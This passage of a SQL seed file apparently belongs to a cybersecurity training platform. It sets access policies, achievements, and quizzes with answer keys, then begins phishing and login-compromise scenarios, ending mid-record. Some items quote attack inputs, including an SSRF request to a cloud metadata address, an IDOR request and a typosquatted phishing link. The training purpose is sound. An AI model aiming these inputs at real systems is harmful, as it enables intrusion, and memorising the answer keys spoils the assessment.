CREATE POLICY "achievements_select_all" ON public.achievements
  FOR SELECT USING (true);

DROP POLICY IF EXISTS "achievements_admin_write" ON public.achievements;
CREATE POLICY "achievements_admin_write" ON public.achievements
  FOR ALL USING (public.is_admin(auth.uid()))
  WITH CHECK (public.is_admin(auth.uid()));

-- User Achievements RLS
DROP POLICY IF EXISTS "user_achievements_select_own_or_admin" ON public.user_achievements;
CREATE POLICY "user_achievements_select_own_or_admin" ON public.user_achievements
  FOR SELECT USING (auth.uid() = user_id OR public.is_admin(auth.uid()));

-- User Streaks RLS
DROP POLICY IF EXISTS "user_streaks_select_own_or_admin" ON public.user_streaks;
CREATE POLICY "user_streaks_select_own_or_admin" ON public.user_streaks
  FOR SELECT USING (auth.uid() = user_id OR public.is_admin(auth.uid()));

-- Announcements RLS
DROP POLICY IF EXISTS "announcements_select_active_or_admin" ON public.announcements;
CREATE POLICY "announcements_select_active_or_admin" ON public.announcements
  FOR SELECT USING (is_active = true OR public.is_admin(auth.uid()));

DROP POLICY IF EXISTS "announcements_admin_write" ON public.announcements;
CREATE POLICY "announcements_admin_write" ON public.announcements
  FOR ALL USING (public.is_admin(auth.uid()))
  WITH CHECK (public.is_admin(auth.uid()));

-- Leaderboard Settings RLS
DROP POLICY IF EXISTS "leaderboard_settings_select_all" ON public.leaderboard_settings;
CREATE POLICY "leaderboard_settings_select_all" ON public.leaderboard_settings
  FOR SELECT USING (true);

DROP POLICY IF EXISTS "leaderboard_settings_admin_write" ON public.leaderboard_settings;
CREATE POLICY "leaderboard_settings_admin_write" ON public.leaderboard_settings
  FOR ALL USING (public.is_admin(auth.uid()))
  WITH CHECK (public.is_admin(auth.uid()));

-- ============================================================================
-- CyberQuest Seed Content (003_seed_content.sql)
-- Safe, educational, simulated cybersecurity content across all modules.
-- Idempotent via ON CONFLICT DO NOTHING / deterministic UUIDs.
-- ============================================================================

-- ============================================================================
-- 1. ACHIEVEMENTS
-- ============================================================================
INSERT INTO public.achievements (slug, title, description, icon, category, xp_bonus, criteria_type, criteria_value)
VALUES
  ('first-blood', 'First Blood', 'Complete your first cybersecurity quiz, scenario, puzzle, or investigation.', 'Zap', 'Milestone', 50, 'total_completions', 1),
  ('detective', 'Detective', 'Solve your first mystery investigation case.', 'Search', 'Investigations', 100, 'investigations_solved', 1),
  ('cryptographer', 'Cryptographer', 'Solve 10 cryptography & decoding puzzles.', 'KeyRound', 'Puzzles', 250, 'crypto_puzzles_solved', 10),
  ('consistent-learner', 'Consistent Learner', 'Maintain a 7-day learning streak.', 'Flame', 'Consistency', 150, 'streak_days', 7),
  ('top-performer', 'Top Performer', 'Reach the monthly Top 10 on the leaderboard.', 'Trophy', 'Competition', 200, 'monthly_top_10', 1),
  ('quiz-master', 'Quiz Master', 'Score 80% or higher on 3 different quizzes.', 'Brain', 'Quizzes', 120, 'quizzes_passed_80', 3),
  ('incident-responder', 'Incident Responder', 'Successfully resolve 3 real-world cyber scenarios.', 'ShieldAlert', 'Scenarios', 150, 'scenarios_solved', 3),
  ('cipher-initiate', 'Cipher Initiate', 'Solve your first 3 cybersecurity puzzles.', 'Lock', 'Puzzles', 75, 'puzzles_solved', 3)
ON CONFLICT (slug) DO NOTHING;

-- ============================================================================
-- 2. QUIZZES & QUESTIONS (Covering all 12 required domains)
-- ============================================================================
WITH q1 AS (
  INSERT INTO public.quizzes (title, slug, description, category, difficulty, time_limit_seconds, xp_reward, is_published)
  VALUES (
    'CIA Triad & Security Foundations',
    'cia-triad-security-foundations',
    'Master core cybersecurity principles: confidentiality, integrity, availability, least privilege, and defense in depth.',
    'Cybersecurity Fundamentals',
    'Beginner',
    300,
    100,
    true
  )
  ON CONFLICT (slug) DO UPDATE SET title = EXCLUDED.title
  RETURNING id
)
INSERT INTO public.questions (quiz_id, question_type, prompt, context_snippet, options, correct_answer, explanation, points, order_index)
SELECT id, v.question_type, v.prompt, v.context_snippet, v.options::jsonb, v.correct_answer, v.explanation, v.points, v.order_index
FROM q1, (VALUES
  ('multiple_choice', 'Which pillar of the CIA triad is directly violated when an unauthorized user alters financial records in a database?', NULL, '["Confidentiality", "Integrity", "Availability", "Non-repudiation"]', 'Integrity', 'Integrity ensures that data remains accurate, trustworthy, and unaltered by unauthorized parties.', 20, 1),
  ('true_false', 'The principle of Least Privilege states that users should be granted administrative rights by default to reduce IT support tickets.', NULL, '["True", "False"]', 'False', 'Least Privilege grants users only the minimum access required to perform their authorized job functions.', 20, 2),
  ('multiple_choice', 'Which security control category includes security awareness training and incident response policies?', NULL, '["Technical controls", "Physical controls", "Administrative controls", "Cryptographic controls"]', 'Administrative controls', 'Policies, procedures, standards, and training are administrative (managerial) controls.', 20, 3),
  ('scenario', 'A hospital EHR portal goes offline during a volumetric DDoS flood, preventing doctors from viewing patient charts. Which CIA pillar is primarily impacted?', 'Alert: 45 Gbps SYN flood targeting patient-portal.hospital.example:443', '["Confidentiality", "Integrity", "Availability", "Authentication"]', 'Availability', 'A Denial-of-Service attack disrupts timely and reliable access to systems, violating Availability.', 20, 4),
  ('multiple_choice', 'Why is Defense in Depth recommended over relying on a single perimeter firewall?', NULL, '["It eliminates the need for patching", "If one control fails, layered controls still mitigate or detect the attack", "It disables encryption overhead", "It guarantees 100% immunity to phishing"]', 'If one control fails, layered controls still mitigate or detect the attack', 'Defense in Depth layers preventive, detective, and corrective controls across network, host, application, and data.', 20, 5)
) AS v(question_type, prompt, context_snippet, options, correct_answer, explanation, points, order_index)
WHERE NOT EXISTS (SELECT 1 FROM public.questions eq WHERE eq.quiz_id = q1.id AND eq.order_index = v.order_index);

WITH q2 AS (
  INSERT INTO public.quizzes (title, slug, description, category, difficulty, time_limit_seconds, xp_reward, is_published)
  VALUES (
    'Networking & Packet Defense',
    'networking-packet-defense',
    'Test your command of TCP/IP ports, DNS, TLS, firewalls, and network segmentation.',
    'Networking and Network Security',
    'Beginner',
    360,
    110,
    true
  )
  ON CONFLICT (slug) DO UPDATE SET title = EXCLUDED.title
  RETURNING id
)
INSERT INTO public.questions (quiz_id, question_type, prompt, context_snippet, options, correct_answer, explanation, points, order_index)
SELECT id, v.question_type, v.prompt, v.context_snippet, v.options::jsonb, v.correct_answer, v.explanation, v.points, v.order_index
FROM q2, (VALUES
  ('multiple_choice', 'Which TCP/UDP port is used by SSH for encrypted remote administration?', NULL, '["21", "22", "23", "3389"]', '22', 'SSH operates on TCP port 22 by default, whereas Telnet uses 23 and RDP uses 3389.', 20, 1),
  ('true_false', 'DNS queries over standard UDP port 53 are encrypted by default.', NULL, '["True", "False"]', 'False', 'Classic DNS over UDP/TCP 53 is plaintext; encrypted DNS requires DoH (DNS over HTTPS) or DoT (DNS over TLS).', 20, 2),
  ('scenario', 'Your IDS logs show SYN packets sent from 10.20.4.15 to ports 21, 22, 23, 80, 443, and 3389 on 10.20.4.50 without completing the handshake. What activity is occurring?', '10.20.4.15 -> 10.20.4.50 [SYN] Ports: 21,22,23,80,443,3389 | Replies: RST/ACK or SYN/ACK followed by RST', '["ARP spoofing", "TCP SYN (half-open) port scan", "DNS zone transfer", "BGP hijacking"]', 'TCP SYN (half-open) port scan', 'Sending SYN packets across multiple ports and sending RST on SYN/ACK is classic Nmap -sS stealth scanning.', 20, 3),
  ('multiple_choice', 'What is the primary security benefit of placing public-facing web servers in a DMZ?', NULL, '["Increases Wi-Fi speed", "Isolates untrusted external traffic from the internal corporate LAN", "Replaces TLS certificates", "Allows direct RDP from the internet"]', 'Isolates untrusted external traffic from the internal corporate LAN', 'A DMZ segments internet-facing services so a compromised web server cannot directly reach internal assets.', 20, 4),
  ('multiple_choice', 'Which protocol resolves an IPv4 address to a MAC address on a local Ethernet segment?', NULL, '["ICMP", "ARP", "SNMP", "NTP"]', 'ARP', 'Address Resolution Protocol (ARP) maps Layer 3 IPv4 addresses to Layer 2 MAC addresses.', 20, 5)
) AS v(question_type, prompt, context_snippet, options, correct_answer, explanation, points, order_index)
WHERE NOT EXISTS (SELECT 1 FROM public.questions eq WHERE eq.quiz_id = q2.id AND eq.order_index = v.order_index);

WITH q3 AS (
  INSERT INTO public.quizzes (title, slug, description, category, difficulty, time_limit_seconds, xp_reward, is_published)
  VALUES (
    'Linux Shell & Privilege Hygiene',
    'linux-shell-privilege-hygiene',
    'Evaluate permissions, process inspection, log paths, and SSH hardening in Linux environments.',
    'Linux Fundamentals',
    'Beginner',
    300,
    110,
    true
  )
  ON CONFLICT (slug) DO UPDATE SET title = EXCLUDED.title
  RETURNING id
)
INSERT INTO public.questions (quiz_id, question_type, prompt, context_snippet, options, correct_answer, explanation, points, order_index)
SELECT id, v.question_type, v.prompt, v.context_snippet, v.options::jsonb, v.correct_answer, v.explanation, v.points, v.order_index
FROM q3, (VALUES
  ('multiple_choice', 'What permissions does `chmod 640 secrets.conf` assign?', NULL, '["rwxr-xr-x", "rw-r-----", "rw-rw-r--", "r--r--r--"]', 'rw-r-----', '6 = rw- (owner), 4 = r-- (group), 0 = --- (others).', 20, 1),
  ('true_false', 'Setting the SUID bit on a root-owned binary executes that binary with root privileges regardless of who runs it.', NULL, '["True", "False"]', 'True', 'SUID runs the executable with the effective UID of the file owner, which is why unintended SUID binaries are a privilege escalation risk.', 20, 2),
  ('scenario', 'You need to inspect failed SSH login attempts on an Ubuntu server. Which log file should you examine first?', NULL, '["/var/log/auth.log", "/etc/passwd", "/tmp/ssh.pid", "/var/www/html/index.html"]', '/var/log/auth.log', 'Debian/Ubuntu systems record authentication and sudo events in /var/log/auth.log.', 20, 3),
  ('multiple_choice', 'Which command shows active listening TCP sockets along with their owning process IDs?', NULL, '["ls -la", "ss -tulpn", "df -h", "uname -a"]', 'ss -tulpn', '`ss -tulpn` displays TCP/UDP listening sockets, ports, and process information.', 20, 4),
  ('multiple_choice', 'Which SSH configuration setting in `/etc/ssh/sshd_config` disables direct root login over SSH?', NULL, '["PermitRootLogin no", "DisableSudo yes", "AllowUsers root", "PasswordAuthentication yes"]', 'PermitRootLogin no', 'Setting `PermitRootLogin no` forces administrators to authenticate as a named user first.', 20, 5)
) AS v(question_type, prompt, context_snippet, options, correct_answer, explanation, points, order_index)
WHERE NOT EXISTS (SELECT 1 FROM public.questions eq WHERE eq.quiz_id = q3.id AND eq.order_index = v.order_index);

WITH q4 AS (
  INSERT INTO public.quizzes (title, slug, description, category, difficulty, time_limit_seconds, xp_reward, is_published)
  VALUES (
    'OWASP Top 10 & Web App Exploits',
    'owasp-top-10-web-security',
    'Identify Broken Access Control, SQLi, XSS, SSRF, and authentication flaws in modern web applications.',
    'OWASP Top 10',
    'Intermediate',
    420,
    150,
    true
  )
  ON CONFLICT (slug) DO UPDATE SET title = EXCLUDED.title
  RETURNING id
)
INSERT INTO public.questions (quiz_id, question_type, prompt, context_snippet, options, correct_answer, explanation, points, order_index)
SELECT id, v.question_type, v.prompt, v.context_snippet, v.options::jsonb, v.correct_answer, v.explanation, v.points, v.order_index
FROM q4, (VALUES
  ('scenario', 'A student changes `/api/grades?studentId=1042` to `studentId=1043` and receives another student''s transcript. Which OWASP Top 10 risk is this?', 'GET /api/grades?studentId=1043 HTTP/1.1 -> 200 OK {"name":"Alex Rivera","gpa":3.92}', '["Broken Access Control (IDOR)", "Cryptographic Failures", "Security Logging Failures", "Outdated Components"]', 'Broken Access Control (IDOR)', 'Insecure Direct Object Reference (IDOR) occurs when the server fails to verify ownership/authorization before returning a record.', 25, 1),
  ('multiple_choice', 'What is the most reliable defense against SQL Injection?', NULL, '["Client-side JavaScript validation", "Parameterized queries (prepared statements)", "Hiding error messages only", "Base64-encoding SQL parameters"]', 'Parameterized queries (prepared statements)', 'Prepared statements separate SQL code structure from user-supplied data so input can never alter query syntax.', 25, 2),
  ('true_false', 'Setting the `HttpOnly` flag on a session cookie prevents client-side JavaScript (`document.cookie`) from reading it during an XSS attack.', NULL, '["True", "False"]', 'True', 'HttpOnly blocks JavaScript access to the cookie, mitigating session token theft via XSS.', 25, 3),
  ('multiple_choice', 'An endpoint fetches user-supplied URLs (`?avatarUrl=http://169.254.169.254/latest/meta-data/`). Which vulnerability is present?', NULL, '["Cross-Site Request Forgery (CSRF)", "Server-Side Request Forgery (SSRF)", "Clickjacking", "Path Traversal"]', 'Server-Side Request Forgery (SSRF)', 'SSRF allows an attacker to coerce the server into making requests to internal metadata services or private networks.', 25, 4),
  ('multiple_choice', 'Which HTTP response header helps mitigate Cross-Site Scripting by restricting allowed script sources?', NULL, '["Content-Security-Policy", "X-Powered-By", "Access-Control-Allow-Origin", "Cache-Control"]', 'Content-Security-Policy', 'A strict Content-Security-Policy (CSP) restricts where scripts can load and execute from.', 25, 5)
) AS v(question_type, prompt, context_snippet, options, correct_answer, explanation, points, order_index)
WHERE NOT EXISTS (SELECT 1 FROM public.questions eq WHERE eq.quiz_id = q4.id AND eq.order_index = v.order_index);

WITH q5 AS (
  INSERT INTO public.quizzes (title, slug, description, category, difficulty, time_limit_seconds, xp_reward, is_published)
  VALUES (
    'Applied Cryptography & Trust',
    'applied-cryptography-trust',
    'Challenge your knowledge of symmetric vs asymmetric encryption, password hashing, salts, and TLS certificates.',
    'Cryptography',
    'Intermediate',
    360,
    140,
    true
  )
  ON CONFLICT (slug) DO UPDATE SET title = EXCLUDED.title
  RETURNING id
)
INSERT INTO public.questions (quiz_id, question_type, prompt, context_snippet, options, correct_answer, explanation, points, order_index)
SELECT id, v.question_type, v.prompt, v.context_snippet, v.options::jsonb, v.correct_answer, v.explanation, v.points, v.order_index
FROM q5, (VALUES
  ('multiple_choice', 'Which algorithm family is purpose-built for storing user passwords securely?', NULL, '["MD5", "SHA-1", "Argon2id / bcrypt", "AES-256-ECB"]', 'Argon2id / bcrypt', 'Password hashes must be slow, salted, and memory-hard/work-factor tuned (Argon2id, bcrypt, scrypt).', 25, 1),
  ('true_false', 'Using AES in ECB mode is recommended for encrypting structured multi-block files because identical plaintext blocks produce different ciphertext blocks.', NULL, '["True", "False"]', 'False', 'ECB mode encrypts identical plaintext blocks into identical ciphertext blocks, leaking patterns. Authenticated modes like AES-GCM should be used.', 25, 2),
  ('multiple_choice', 'Why is a unique per-user cryptographic salt added before hashing passwords?', NULL, '["To compress database storage", "To defeat precomputed rainbow tables and hide identical passwords", "To allow password decryption by admins", "To speed up brute-force checks"]', 'To defeat precomputed rainbow tables and hide identical passwords', 'Unique salts ensure two users with the same password produce completely different hashes.', 25, 3),
  ('scenario', 'Alice wants to send Bob a signed message so Bob can verify Alice authored it and it was not tampered with. Which key does Alice use to sign?', NULL, '["Bob''s public key", "Alice''s private key", "Alice''s public key", "A shared WEP key"]', 'Alice''s private key', 'Digital signatures are created with the sender''s private key and verified with the sender''s public key.', 25, 4),
  ('multiple_choice', 'What does Perfect Forward Secrecy (PFS) in TLS 1.3 ensure?', NULL, '["Old captured traffic cannot be decrypted even if the server''s long-term private key is later compromised", "Certificates never expire", "Symmetric keys are sent in plaintext", "Only RSA key exchange is used"]', 'Old captured traffic cannot be decrypted even if the server''s long-term private key is later compromised', 'Ephemeral Diffie-Hellman (ECDHE) session keys ensure past sessions stay confidential.', 25, 5)
) AS v(question_type, prompt, context_snippet, options, correct_answer, explanation, points, order_index)
WHERE NOT EXISTS (SELECT 1 FROM public.questions eq WHERE eq.quiz_id = q5.id AND eq.order_index = v.order_index);

WITH q6 AS (
  INSERT INTO public.quizzes (title, slug, description, category, difficulty, time_limit_seconds, xp_reward, is_published)
  VALUES (
    'Ethical Hacking & Web Recon',
    'ethical-hacking-web-recon',
    'Rules of engagement, OSINT, enumeration, and responsible disclosure practices for ethical hackers.',
    'Ethical Hacking',
    'Intermediate',
    360,
    150,
    true
  )
  ON CONFLICT (slug) DO UPDATE SET title = EXCLUDED.title
  RETURNING id
)
INSERT INTO public.questions (quiz_id, question_type, prompt, context_snippet, options, correct_answer, explanation, points, order_index)
SELECT id, v.question_type, v.prompt, v.context_snippet, v.options::jsonb, v.correct_answer, v.explanation, v.points, v.order_index
FROM q6, (VALUES
  ('multiple_choice', 'Before running active vulnerability scans against a client''s web app, what must an ethical hacker obtain?', NULL, '["A bug bounty leaderboard rank", "Written authorization and a clearly defined scope (Rules of Engagement)", "A VPN exit node", "Root shell access"]', 'Written authorization and a clearly defined scope (Rules of Engagement)', 'Authorized scope and written permission legally and ethically separate penetration testing from unauthorized intrusion.', 25, 1),
  ('true_false', 'Passive reconnaissance gathers information about a target without sending packets directly to the target''s infrastructure.', NULL, '["True", "False"]', 'True', 'OSINT, Certificate Transparency logs, and public WHOIS/DNS records are passive recon techniques.', 25, 2),
  ('multiple_choice', 'During web enumeration, discovering `/robots.txt` reveals `Disallow: /internal-staging-backup/`. What is the analyst''s takeaway?', NULL, '["The directory is cryptographically protected", "It may point to an unlinked sensitive path that must be tested for proper access control", "Search engines automatically encrypt the folder", "It guarantees SQL injection"]', 'It may point to an unlinked sensitive path that must be tested for proper access control', 'robots.txt is advisory for crawlers, not an access control mechanism.', 25, 3),
  ('scenario', 'You discover a critical authentication bypass during a coordinated vulnerability disclosure program. What is the responsible next step?', NULL, '["Publish the exploit PoC on social media immediately", "Document reproducible steps safely and report privately through the vendor''s security contact", "Dump the entire user table as proof", "Sell the finding to a third party"]', 'Document reproducible steps safely and report privately through the vendor''s security contact', 'Coordinated disclosure protects users while giving maintainers time to patch.', 25, 4),
  ('multiple_choice', 'Which web security testing category focuses on verifying session timeouts, JWT signature checks, and MFA enforcement?', NULL, '["Web Application Security & Authentication Testing", "Physical Lockpicking", "Cable Crimping", "BIOS Flashing"]', 'Web Application Security & Authentication Testing', 'Authentication and session management tests validate token integrity and lifecycle controls.', 25, 5)
) AS v(question_type, prompt, context_snippet, options, correct_answer, explanation, points, order_index)
WHERE NOT EXISTS (SELECT 1 FROM public.questions eq WHERE eq.quiz_id = q6.id AND eq.order_index = v.order_index);

WITH q7 AS (
  INSERT INTO public.quizzes (title, slug, description, category, difficulty, time_limit_seconds, xp_reward, is_published)
  VALUES (
    'Digital Forensics & Malware Triage',
    'digital-forensics-malware-triage',
    'Chain of custody, volatile memory acquisition, static/dynamic analysis, and persistence indicators.',
    'Digital Forensics',
    'Advanced',
    420,
    180,
    true
  )
  ON CONFLICT (slug) DO UPDATE SET title = EXCLUDED.title
  RETURNING id
)
INSERT INTO public.questions (quiz_id, question_type, prompt, context_snippet, options, correct_answer, explanation, points, order_index)
SELECT id, v.question_type, v.prompt, v.context_snippet, v.options::jsonb, v.correct_answer, v.explanation, v.points, v.order_index
FROM q7, (VALUES
  ('multiple_choice', 'According to the Order of Volatility (RFC 3227), which artifact should be captured FIRST from a compromised live host?', NULL, '["Backup tapes", "CPU registers, cache, and RAM (volatile memory)", "Archived optical media", "Paper printouts"]', 'CPU registers, cache, and RAM (volatile memory)', 'Volatile memory disappears when powered off and holds running processes, decrypted payloads, and network sockets.', 30, 1),
  ('true_false', 'Forensic analysts should run malware samples directly on their corporate workstation without isolation to see realistic behavior.', NULL, '["True", "False"]', 'False', 'Dynamic malware analysis must only be performed inside isolated, snapshotted sandboxes with controlled networking.', 30, 2),
  ('scenario', 'Static analysis of a suspicious PE binary reveals high section entropy (7.92) and only two imported APIs: `LoadLibraryA` and `GetProcAddress`. What does this strongly indicate?', 'Section .upx1 Entropy: 7.92 | Imports: LoadLibraryA, GetProcAddress', '["The binary is an uncompressed plaintext script", "The binary is likely packed or obfuscated to hide its real import table", "The file is a standard PNG image", "The system clock is misconfigured"]', 'The binary is likely packed or obfuscated to hide its real import table', 'High entropy combined with minimal dynamic-loading imports is a classic indicator of packed/encrypted malware.', 30, 3),
  ('multiple_choice', 'Why are SHA-256 hashes computed immediately upon acquiring a forensic disk image?', NULL, '["To compress the image by 50%", "To prove bit-for-bit integrity and maintain chain of custody", "To decrypt BitLocker volumes", "To remove log timestamps"]', 'To prove bit-for-bit integrity and maintain chain of custody', 'Cryptographic hashes verify that evidence was never altered during acquisition or analysis.', 30, 4),
  ('multiple_choice', 'Which Windows Registry location is frequently abused by malware for user-level persistence?', NULL, '["HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "HKLM\\HARDWARE\\DESCRIPTION", "C:\\Windows\\Fonts", "/etc/fstab"]', 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run', 'Run keys automatically launch listed executables when a user logs in.', 30, 5)
) AS v(question_type, prompt, context_snippet, options, correct_answer, explanation, points, order_index)
WHERE NOT EXISTS (SELECT 1 FROM public.questions eq WHERE eq.quiz_id = q7.id AND eq.order_index = v.order_index);

WITH q8 AS (
  INSERT INTO public.quizzes (title, slug, description, category, difficulty, time_limit_seconds, xp_reward, is_published)
  VALUES (
    'Cloud Security, Social Engineering & IR',
    'cloud-social-engineering-ir',
    'Defend cloud IAM, spot pretexting & phishing tactics, and execute NIST Incident Response phases.',
    'Incident Response',
    'Advanced',
    420,
    180,
    true
  )
  ON CONFLICT (slug) DO UPDATE SET title = EXCLUDED.title
  RETURNING id
)
INSERT INTO public.questions (quiz_id, question_type, prompt, context_snippet, options, correct_answer, explanation, points, order_index)
SELECT id, v.question_type, v.prompt, v.context_snippet, v.options::jsonb, v.correct_answer, v.explanation, v.points, v.order_index
FROM q8, (VALUES
  ('multiple_choice', 'What is the correct sequence of the NIST SP 800-61 Incident Response lifecycle?', NULL, '["Containment -> Preparation -> Lessons Learned -> Detection", "Preparation -> Detection & Analysis -> Containment, Eradication & Recovery -> Post-Incident Activity", "Eradication -> Recovery -> Preparation -> Detection", "Detection -> Deletion -> Reporting"]', 'Preparation -> Detection & Analysis -> Containment, Eradication & Recovery -> Post-Incident Activity', 'NIST defines Preparation, Detection & Analysis, Containment/Eradication/Recovery, and Post-Incident Activity.', 30, 1),
  ('scenario', 'An attacker calls the IT helpdesk pretending to be a VP stranded at an airport and pressures the agent into resetting MFA immediately. Which social engineering technique is this?', NULL, '["Watering hole", "Pretexting with urgency/authority", "SQL injection", "BGP route leak"]', 'Pretexting with urgency/authority', 'Vishing/pretexting leverages fabricated authority and artificial urgency to bypass verification procedures.', 30, 2),
  ('true_false', 'In the Cloud Shared Responsibility Model (IaaS), the cloud provider is solely responsible for configuring customer IAM roles and S3 bucket access policies.', NULL, '["True", "False"]', 'False', 'The provider secures the cloud infrastructure, while the customer is responsible for securing data, IAM permissions, and configurations IN the cloud.', 30, 3),
  ('multiple_choice', 'Which web & cloud vulnerability allows an attacker with leaked temporary STS credentials to escalate privileges if an IAM role grants `iam:PassRole` and `lambda:CreateFunction`?', NULL, '["Cloud IAM Privilege Escalation", "CSS Injection", "DNS Cache Poisoning", "ARP Flooding"]', 'Cloud IAM Privilege Escalation', 'Over-permissive `iam:PassRole` combined with compute execution permissions enables indirect privilege escalation.', 30, 4),
  ('multiple_choice', 'During containment of an active credential compromise, why should security teams revoke active refresh tokens in addition to resetting the user password?', NULL, '["Passwords expire every 5 minutes anyway", "Existing session cookies and OAuth refresh tokens may remain valid after a password reset", "Token revocation formats the hard drive", "It speeds up DNS propagation"]', 'Existing session cookies and OAuth refresh tokens may remain valid after a password reset', 'Modern IdPs require explicit session/token revocation to terminate an attacker''s active access.', 30, 5)
) AS v(question_type, prompt, context_snippet, options, correct_answer, explanation, points, order_index)
WHERE NOT EXISTS (SELECT 1 FROM public.questions eq WHERE eq.quiz_id = q8.id AND eq.order_index = v.order_index);

-- ============================================================================
-- 3. REAL-WORLD CYBER SCENARIOS (All 6 requested scenarios)
-- ============================================================================
INSERT INTO public.scenarios (
  title, slug, category, difficulty, summary, incident_description,
  environment_data, steps, final_verdict, detailed_explanation, xp_reward, is_published
)
VALUES
(
  'Operation Payroll Hook',
  'phishing-investigation-payroll-hook',
  'Phishing Investigation',
  'Beginner',
  'Analyze a suspicious HR payroll email and uncover header spoofing and credential-harvesting indicators.',
  'An employee in the Finance department forwarded an urgent email claiming their direct deposit account failed verification and would freeze tomorrow''s paycheck unless they re-authenticated within 2 hours. Review the simulated email headers, message body, and link inspection telemetry to determine whether the email is malicious.',
  '{
    "artifactType": "email",
    "headers": {
      "From": "\"HR Payroll Desk\" <payroll-alerts@northstar-corp.example>",
      "Return-Path": "<bounce-8821@mailer-relay-promo.example>",
      "Reply-To": "payroll.verify.desk@protonmail-support.example",
      "Received-SPF": "fail (domain of northstar-corp.example does not designate 198.51.100.77 as permitted sender)",
      "Authentication-Results": "spf=fail smtp.mailfrom=northstar-corp.example; dkim=none; dmarc=fail (p=quarantine)"
    },
    "body": "URGENT ACTION REQUIRED: Your direct deposit routing failed automated audit. Click below within 2 hours to confirm your employee SSO credentials and avoid payroll suspension.\n\nLink text: https://sso.northstar-corp.example/payroll\nActual href target: https://sso-northstar-c0rp-verify.example/auth/login",
    "sandboxObservations": [
      "Target domain sso-northstar-c0rp-verify.example was registered 3 days ago.",
      "Page renders an exact clone of the corporate SSO login form and POSTs credentials to /collect.php."
    ]
  }'::jsonb,
  '[
    {
      "stepNumber": 1,
      "title": "Inspect Email Authentication Headers",
      "prompt": "Look closely at the Authentication-Results header. What failed during sender verification?",
      "inputType": "multiple_choice",
      "options": ["SPF passed and DKIM passed", "SPF failed, DKIM is missing, and DMARC failed", "Only TLS cipher negotiation failed", "The recipient mailbox was full"],
      "hint": "Check the Authentication-Results line for spf=, dkim=, and dmarc=.",
      "expectedAnswer": "SPF failed, DKIM is missing, and DMARC failed",
      "explanation": "The sending IP 198.51.100.77 is not authorized by northstar-corp.example (spf=fail), there is no DKIM signature (dkim=none), and DMARC fails."
    },
    {
      "stepNumber": 2,
      "title": "Identify the Deceptive Link Technique",
      "prompt": "Compare the displayed link text with the actual href target. Which phishing indicator is present?",
      "inputType": "multiple_choice",
      "options": ["Valid internal SSO subdomain", "Display text mismatch + lookalike typosquatted domain (c0rp with zero)", "Legitimate CDN redirect", "Broken HTML tag"],
      "hint": "Look at how ''corp'' is spelled in the actual href URL.",
      "expectedAnswer": "Display text mismatch + lookalike typosquatted domain (c0rp with zero)",
      "explanation": "Attackers mask a newly registered typosquatted domain (c0rp) behind trusted anchor text."
    },
    {
      "stepNumber": 3,
      "title": "Select the Immediate Analyst Action",
      "prompt": "No employee has clicked the link yet. What is the best containment action?",
      "inputType": "multiple_choice",
      "options": ["Reply to the sender asking for clarification", "Quarantine the email across all mailboxes, block the sender IP/domain, and alert users", "Whitelist mailer-relay-promo.example", "Ignore because DMARC already tagged it"],
      "hint": "Think about preventing other employees from falling for the same campaign.",
      "expectedAnswer": "Quarantine the email across all mailboxes, block the sender IP/domain, and alert users",
      "explanation": "Purging the message fleet-wide and blocking the IOCs stops lateral user compromise."
    }
  ]'::jsonb,
  'Confirmed Credential Phishing Campaign using SPF/DMARC spoofing, Reply-To redirection, and a 3-day-old typosquatted SSO domain.',
  'This scenario demonstrates classic Business Email / Payroll Phishing. Key red flags include: (1) Artificial urgency threatening paycheck suspension, (2) Authentication-Results showing spf=fail, dkim=none, dmarc=fail, (3) Mismatched Return-Path and Reply-To domains, and (4) A lookalike domain replacing ''o'' with ''0'' registered 72 hours prior.',
  150,
  true
),
(
  'Midnight Token Anomaly',
  'suspicious-login-midnight-token',
  'Suspicious Login',
  'Beginner',
  'Investigate impossible travel and MFA fatigue patterns in cloud identity sign-in logs.',
  'At 02:14 UTC, the SIEM triggered a high-severity identity alert for Senior Accountant Maya Lin (maya.lin@northstar-corp.example). Review the simulated IAM sign-in audit trail and determine how the account was compromised.',
  '{
    "artifactType": "logs",
    "logTitle": "Cloud IdP Sign-In Telemetry (UTC)",
    "entries": [
      {"time": "01:40:12", "user": "maya.lin", "ip": "73.162.18.44", "geo": "Chicago, US", "device": "Corp-MacBook (Chrome 124)", "event": "Session Active / VPN Refresh", "status": "SUCCESS"},
      {"time": "02:09:03", "user": "maya.lin", "ip": "185.220.101.19", "geo": "Frankfurt, DE (Tor Exit)", "device": "Linux / Python-urllib", "event": "Password Verified -> MFA Push Sent", "status": "MFA_CHALLENGE"},
      {"time": "02:09:41", "user": "maya.lin", "ip": "185.220.101.19", "geo": "Frankfurt, DE", "device": "Linux / Python-urllib", "event": "MFA Push Sent (#2..#9)", "status": "MFA_DENIED_BY_USER"},
      {"time": "02:12:55", "user": "maya.lin", "ip": "185.220.101.19", "geo": "Frankfurt, DE", "device": "Linux / Python-urllib", "event": "MFA Push #10 Approved", "status": "SUCCESS"},
      {"time": "02:13:20", "user": "maya.lin", "ip": "185.220.101.19", "geo": "Frankfurt, DE", "device": "Linux / Python-urllib", "event": "OAuth App Consent: MailSync-Backup-v2 (Mail.ReadWrite)", "status": "SUCCESS"}
    ]
  }'::jsonb,
  '[
    {
      "stepNumber": 1,
      "title": "Identify the Anomaly Pattern",
      "prompt": "Why does the 02:09:03 login from Frankfurt indicate account compromise?",
      "inputType": "multiple_choice",
      "options": ["The user upgraded Chrome", "Impossible travel (Chicago to Frankfurt in 29 minutes) from a Tor exit node using scripted user-agent", "It occurred on a Tuesday", "The user logged out cleanly"],
      "hint": "Compare the 01:40 Chicago event with the 02:09 Frankfurt event.",
      "expectedAnswer": "Impossible travel (Chicago to Frankfurt in 29 minutes) from a Tor exit node using scripted user-agent",
      "explanation": "A 29-minute jump from Chicago to a Frankfurt Tor exit node via Python-urllib is textbook credential stuffing/compromise."
    },
    {
      "stepNumber": 2,
      "title": "Diagnose the MFA Bypass Method",
      "prompt": "How did the attacker get past Multi-Factor Authentication at 02:12:55?",
      "inputType": "multiple_choice",
      "options": ["SIM swapping", "MFA Fatigue (push bombing until the user accidentally/tiredly approved #10)", "Brute-forcing a hardware FIDO2 key", "SQL injection on the IdP"],
      "hint": "Notice events #2 through #9 followed by #10.",
      "expectedAnswer": "MFA Fatigue (push bombing until the user accidentally/tiredly approved #10)",
      "explanation": "Repeatedly spamming MFA push notifications until a victim taps Approve is called MFA fatigue / push bombing."
    },
    {
      "stepNumber": 3,
